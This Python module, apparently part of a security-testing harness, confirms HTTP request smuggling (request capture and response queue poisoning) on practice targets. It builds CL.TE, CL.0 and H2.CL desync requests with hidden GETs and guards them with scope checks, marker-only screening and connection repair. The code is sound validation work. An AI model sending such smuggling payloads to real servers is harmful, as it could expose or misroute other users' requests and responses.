"""Whether one client's request can be read or answered wrongly by another (validators.http_request_smuggling.request_capture;
CWE-444). Practice targets only (engagement.practice_targets, asked at every send).

Two connections of ours. The first sends the request with a hidden one in it, the second an ordinary read that carries a
random marker of ours. It needs a front server that shares its connections between clients.
  Capture: the hidden GET asks for a page that shows one of its request headers, and ends inside that header. The marked
           request becomes the rest of it, and the page shows the marker.
  Queue:   the hidden GET is whole, so one answer too many is on the connection. The marked request gets that one, and our
           next read gets the answer that belongs to the marked request.
Every answer is searched for our own marker and for what we know of the page, and dropped (`Marks.screen`): neither the
record nor the result holds its text, on a practice target either. An answer that is none of ours stops the check.
After a queue round the connection behind is ended with a last hidden GET that says `Connection: close`, and the page is
read again; when it does not read as before, the result begins with LEFT CHANGED.
"""
from __future__ import annotations

import asyncio
from collections.abc import Callable
from dataclasses import dataclass
from typing import Any
from urllib.parse import urlsplit

from harness import practice_targets, wire_raw
from harness.models import Finding, HttpExchange
from harness.wire_raw import WireRequest, WireResponse
from harness.run_context_scope import ScopePolicy
from .base import ValidationResult, artifact_id_of
from .desync_leg import Desync, DesyncLeg, Foreign, NotHttp2, address, hidden_get, post, random_name, status_only
from .probe_leg import Stopped
from .random_order import follows

REPEATS = 3
_WAITS = (0.05, 0.05, 0.2, 0.2, 0.5, 0.5, 1.0)      # seconds before each look at the page after a repair
_HEADERS = ("User-Agent", "Referer")
_SEEN, _NOT_SEEN = b"our marker", b""


@dataclass(frozen=True)
class Way:
    """One disagreement: `cut(url, hidden)` puts `hidden` behind the end of a request of ours, `whole(url, hidden)` leaves it
    inside the body."""
    label: str
    cut: Callable[[str, bytes], WireRequest]
    whole: Callable[[str, bytes], WireRequest]
    http2: bool = False


def _chunked(url: str, hidden: bytes) -> WireRequest:
    return post(url, b"0\r\n\r\n" + hidden, ("Transfer-Encoding", "chunked"))


def _h2_length(url: str, hidden: bytes, length: str = "0") -> WireRequest:
    request = post(url, hidden, length=length)
    return WireRequest("POST", url, tuple((k.lower(), v) for k, v in request.headers), hidden)


WAYS = (Way("CL.TE", _chunked, lambda url, hidden: post(url, b"0\r\n\r\n" + hidden)),
        Way("CL.0", lambda url, hidden: post(url, hidden), lambda url, hidden: post(url, b"x" * len(hidden))),
        Way("H2.CL", _h2_length, lambda url, hidden: _h2_length(url, hidden, ""), http2=True))


class Marks:
    """What may be known of an answer: whether it holds our marker, and whether it is the page or one of our addresses."""

    def __init__(self, sends: Desync) -> None:
        assert sends.reader is not None
        self.reader, self.marker, self.strange = sends.reader, "", False
        self.on_page = False        # whether the last answer was the page

    def screen(self, got: WireResponse) -> WireResponse:
        seen = bool(self.marker) and self.marker in got.text
        self.on_page = self.reader.is_page(got)
        known = seen or self.on_page or any(self.reader.is_for(got, name) for name in self.reader.names)
        self.strange = self.strange or not (known or got.status in (400, 405, 500, 501, 502, 504))
        kept = status_only(got)
        kept.body = _SEEN if seen else _NOT_SEEN
        return kept


class RequestCaptureValidator(DesyncLeg):
    name = "request_capture"
    finding_class = "request_capture"
    finding_classes = {"request_capture", "request capture", "response queue poisoning", "response_queue_poisoning"}
    cwe = "CWE-444"
    # Capture: each way once, then 3 and 3 rounds. Queue: a round and its repair, 3 more of both, 3 controls.
    least_writes = len(WAYS) + 2 * REPEATS + 2 * (1 + REPEATS) + REPEATS

    def _key(self, exchange: HttpExchange) -> Any:
        return ScopePolicy.origin_of(exchange.url)      # it is the front server's doing, whatever the address

    async def examine(self, finding: Finding, exchange: HttpExchange) -> ValidationResult:
        if why := practice_targets.refusal(self.run_context, exchange.url):
            return self._skip(why)
        plain = Desync(self, finding, exchange)
        await plain.learn()
        marks = Marks(plain)
        shows = await self._shown_header(plain, marks)
        found: list[str] = []
        left_out = ""
        for way in WAYS:
            sends = plain if not way.http2 else self._over_http2(finding, exchange, plain)
            before = sends.sent
            try:
                if way.http2 and not wire_raw.h2_candidate(self.run_context, plain.url):
                    raise NotHttp2("HTTP/2 is off for this address")
                proof, queue = await self._either(sends, marks, way, shows)
            except NotHttp2:
                if sends.sent > before:     # it did speak it a moment ago
                    raise
                left_out = f"; {way.label} was left out, as HTTP/2 is not spoken here"
                continue
            if proof is not None:
                found.append(f"the request line of another connection of ours was shown to us on a page that shows its {shows} header")
            if queue is not None:
                found.append("our next read got the answer that belonged to a request on another connection of ours")
            if found:
                return self._told(sends, way, found, proof or queue)
        return self._nothing("no request on one connection of ours reached into another one"
                             + ("" if shows else " (only the order of the answers was tried: the page shows none of its request headers)") + left_out)

    async def _either(self, sends: Desync, marks: Marks, way: Way, shows: str) -> tuple[Any, Any]:
        """The first attack of the capture and of the queue, None for one that is not proven."""
        proof = (await self._proves(lambda real: self._capture(sends, marks, way, shows, real))) if shows else None
        queue = None
        if proof is not None or not shows:
            queue = await self._proves(lambda real: self._queue(sends, marks, way, real))
        return proof, queue

    def _over_http2(self, finding: Finding, exchange: HttpExchange, plain: Desync) -> Desync:
        sends = Desync(self, finding, exchange, http2=True)
        sends.case_ref, sends.reader, sends.sent, sends.writes = plain.case_ref, plain.reader, plain.sent, plain.writes
        return sends

    async def _shown_header(self, sends: Desync, marks: Marks) -> str:
        """The request header the page shows, "" when it shows none of those that are tried."""
        for header in _HEADERS:
            marks.marker = random_name()
            async with sends.open(marks.screen) as at:
                if self._seen(await sends.send(at, WireRequest("GET", sends.url, ((header, marks.marker),)))):
                    return header
        return ""

    @staticmethod
    def _seen(got: Any) -> bool:
        return got.response is not None and got.response.body == _SEEN

    async def _proves(self, one: Callable[[bool], Any]) -> Any:
        """The first attack's result when it and every later round fit, else None."""
        first = await one(True)
        if not first[0]:
            return None

        async def attack() -> bool:
            return (await one(True))[0]

        async def control() -> bool:
            return not (await one(False))[0]
        return first if await follows(attack, control, REPEATS) else None

    async def _ordinary(self, sends: Desync, marks: Marks, at: Any, marked: WireRequest, shown: bool) -> Any:
        """The marked request answered in the ordinary way: with the marker only where the address itself shows it."""
        for _ in range(2):      # once more when the server ended the connection just as we asked
            await at.renew()
            got = await sends.send(at, marked)
            if got.response is not None or got.error.startswith("timeout"):
                break
        self._stop_if_strange(marks)
        if got.response is None or self._seen(got) is not shown:
            raise Stopped("the marked request is not answered the same way each time")
        return got

    @staticmethod
    def _stop_if_strange(marks: Marks) -> None:
        if marks.strange:
            raise Foreign("an answer was neither the page nor for an address of ours, and did not hold our marker; it may belong to "
                          "somebody else. Nothing of it was kept, and no further round was sent")

    async def _capture(self, sends: Desync, marks: Marks, way: Way, header: str, real: bool) -> tuple[bool, Any, Any]:
        await sends.pause()
        marks.marker = random_name()
        host = urlsplit(sends.url).netloc
        parts = urlsplit(sends.url)
        path = (parts.path or "/") + (f"?{parts.query}" if parts.query else "")
        hidden = f"GET {path} HTTP/1.1\r\nHost: {host}\r\n{header}: x".encode("latin-1")
        marked = WireRequest("GET", f"{sends.url}{'&' if parts.query else '?'}m={marks.marker}")
        async with sends.open(marks.screen) as other:
            base = await self._ordinary(sends, marks, other, marked, False)
            # A page that shows the request before it would show the marker now.
            base = await self._ordinary(sends, marks, other, marked, False)
            async with sends.open(status_only) as ours:
                await sends.send(ours, (way.cut if real else way.whole)(sends.url, hidden), hidden=(WireRequest("GET", sends.url),))
                await other.renew()     # a front server may end a connection at any time; another one of ours serves as well
                got = await sends.send(other, marked)
        self._stop_if_strange(marks)
        return self._seen(got), base, got

    async def _queue(self, sends: Desync, marks: Marks, way: Way, real: bool) -> tuple[bool, Any, Any]:
        await sends.pause()
        reader = marks.reader
        if not reader.names_it:
            return False, None, None        # the answer for the marked address would not show the marker
        name, marks.marker = random_name(), random_name()
        reader.names |= {name, marks.marker}
        marked = WireRequest("GET", address(sends.url, marks.marker))
        touched = False
        try:
            async with sends.open(marks.screen) as other, sends.open(marks.screen) as ours:
                base = await self._ordinary(sends, marks, other, marked, True)
                # Another client's address on the page itself would look like its answer.
                await self._ordinary(sends, marks, ours, WireRequest("GET", sends.url), False)
                touched, ours.screen = True, status_only
                carrier = (way.cut if real else way.whole)(sends.url, hidden_get(sends.url, name, whole=True))
                await ours.renew()
                await sends.send(ours, carrier, hidden=(WireRequest("GET", address(sends.url, name)),))
                ours.screen = marks.screen
                await other.renew()
                await sends.send(other, marked)
                await ours.renew()
                got = await sends.read(ours)
            self._stop_if_strange(marks)
        finally:
            if real and touched:
                await self._repair(sends, marks, way)
        return self._seen(got), base, got

    async def _repair(self, sends: Desync, marks: Marks, way: Way) -> None:
        """End the connection behind, with the answer that is one too many on it, and look at the page again."""
        name = random_name()
        marks.reader.names.add(name)
        hidden = hidden_get(sends.url, name, whole=True, extra="Connection: close\r\n")
        try:
            async with sends.open(status_only) as at:
                await sends.send(at, way.cut(sends.url, hidden), hidden=(WireRequest("GET", address(sends.url, name)),))
            good, strange = 0, marks.strange
            for wait in _WAITS:     # the front server may notice late that the connection behind it has ended
                await asyncio.sleep(wait)
                async with sends.open(marks.screen) as at:
                    got = (await sends.read(at)).response
                good = good + 1 if got is not None and marks.on_page else 0
                marks.strange = strange     # it may be the answer to a form of ours that was still on the connection
                if good == 2:
                    return
            raise Stopped("the page does not read as before")
        except Stopped as stopped:
            raise Stopped(f"LEFT CHANGED: the connection between the two servers may still be one answer behind ({stopped.reason}); "
                          "restart the front server of this practice target", stopped.guardrail) from None

    def _told(self, sends: Desync, way: Way, found: list[str], first: Any) -> ValidationResult:
        at = urlsplit(sends.url).path or "/"
        return self._result(
            "confirmed", f"One client can reach into another client's request at {at}: {way.label} ({self.cwe})", confidence=0.95,
            raw={"form": way.label, "path": at, "writes": sends.writes, "requests": sends.sent},
            evidence=f"Two connections of ours; the second carried a random marker. {'; '.join(found).capitalize()}: "
                     f"{REPEATS + 1} of {REPEATS + 1} times, and never in {REPEATS} rounds with the hidden request inside the body. Only "
                     "our marker was looked for; the text of the answers was not kept. The connection was put back in order after each round."
        ).with_artifacts(baseline=artifact_id_of(first[1].outcomes[0]), attack=artifact_id_of(first[2].outcomes[0]))


__all__ = ["REPEATS", "WAYS", "Marks", "RequestCaptureValidator"]
